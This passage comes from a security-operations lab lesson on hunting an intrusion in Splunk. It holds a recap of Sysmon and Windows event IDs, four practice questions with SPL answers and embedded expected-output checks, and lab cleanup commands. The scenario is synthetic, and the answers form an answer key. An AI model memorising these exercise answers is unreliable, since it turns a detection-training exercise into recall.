| Piece | What it does |
|---|---|
| `EventID=22` | Sysmon DNS query. |
| `count` | Total queries per host. |
| `dc(QueryName) AS distinct_names` | How many *different* names per host. |
| `sort - count` | Busiest first. |

**How this leads to the next step.** You have the raw facts: a malicious macro on WS-FIN-07, an
implant with two persistence mechanisms, a domain admin's RDP session, and a file server doing strange
DNS. Lesson 03 starts from the alert and connects them into one intrusion.

---

## What you learned

- Sysmon IDs 1, 3, 10, 11, 12, 13, 22 and Windows IDs 4624, 4625, 4648, 4672, 4688, 4698, 4720, 4728,
  1102, 5140, 7045, 5001/5007: what each means. Rare events (one Sysmon 10, one 1102) deserve reading.
- Macros: `` `sysmon` ``, `` `winsec` ``, `` `winsys` ``. Fields: `process_name`, `parent_process_name`.
- Baseline: WS-FIN-07 is the busiest host (106); SYSTEM starts most processes (333) - "who" is weak, the
  parent matters.
- EXCEL.EXE normally starts `splwow64.exe`; on WS-FIN-07 at 09:31:40 it started `cmd.exe` as j.harlow.
- GUIDs stitch process trees: `OUTLOOK > EXCEL > cmd > powershell > schtasks / msteamsupd.exe`.
  Subsearches automate the copy-paste.
- Sysmon 1 adds hashes, parent command line, GUIDs and PE metadata; 4688 shows `%%1938` (limited token)
  and `S-1-16-8192` (Medium).
- Encoded PowerShell: 144 benign SCCM runs vs 1 malicious download cradle. Decode as UTF-16LE.
- Only one RDP logon: m.reyes (domain admin) into WS-FIN-07 at 08:47:05.
- Run keys: 6 OneDrive (normal), 1 PowerShell-written `TeamsUpdater` → escalate.
- SRV-FILE-01: 636 DNS queries, 636 unique names → possible DNS tunnelling.

## Practice on your own

**1. Which process made the most DNS queries on WS-FIN-07, and for which name?**

<details><summary>Answer</summary>

```spl
`sysmon` EventID=22 QueryName="sync.cloudmetrics-api.test" | stats count min(_time) AS first by Computer Image
| eval first=strftime(first, "%H:%M:%S")
```
<!-- expect: msteamsupd.exe; 158; 09:32:05 -->

`msteamsupd.exe` asked for `sync.cloudmetrics-api.test` 158 times, starting at 09:32:05 - two seconds
after it started. (To find the name yourself, start with
`` `sysmon` EventID=22 Computer="WS-FIN-07*" | stats count by QueryName | sort - count ``.)
</details>

**2. How many failed logons (4625) are there, and are any of them worrying?**

<details><summary>Answer</summary>

```spl
`winsec` EventID=4625 | stats count by Computer TargetUserName IpAddress Status SubStatus
```
<!-- expect: 0xc000006a; 127.0.0.1 -->

Six, one per workstation user, each from `127.0.0.1` (the machine itself) with `SubStatus 0xc000006a`
(wrong password). One typo per person per day at the local keyboard: normal.
</details>

**3. Which programs does the SYSTEM account start most often?**

<details><summary>Answer</summary>

```spl
index=sysmon EventID=1 User="NT AUTHORITY\\SYSTEM" | stats count by process_name | sort - count | head 5
```
<!-- expect: powershell.exe; RuntimeBroker.exe -->

`powershell.exe` (145), `RuntimeBroker.exe` (66), `backgroundTaskHost.exe` (51), `taskhostw.exe` (48),
`gpupdate.exe` (12). 144 of the 145 PowerShell runs are SCCM; the 145th is the attacker running as
SYSTEM on the file server (lesson 03).
</details>

**4. What did `msteamsupd.exe` write to disk?**

<details><summary>Answer</summary>

```spl
`sysmon` EventID=11 Computer="WS-FIN-07*" Image="*\\msteamsupd.exe" | table _time TargetFilename
```
<!-- expect: pe.exe -->

One file: `C:\Users\Public\pe.exe` at 10:36:50. A tool dropped into a public folder - lesson 03 finds
out what it really is.
</details>

## Clean up

When you are done with this lesson, in PowerShell in `C:\Users\omara\soc-lab`:

```powershell
.\lab lesson stop 02
```

This stops the services this lesson started, resets the lesson's state and frees the memory. Splunk's
data is kept, so the next start is quick. `.\lab lesson stop 02 --wipe` also deletes the stored data,
so the next start rebuilds everything from scratch.

## Next lesson: [03 - Splunk SPL: triage one alert into a full incident](03-splunk-spl-triage.md)
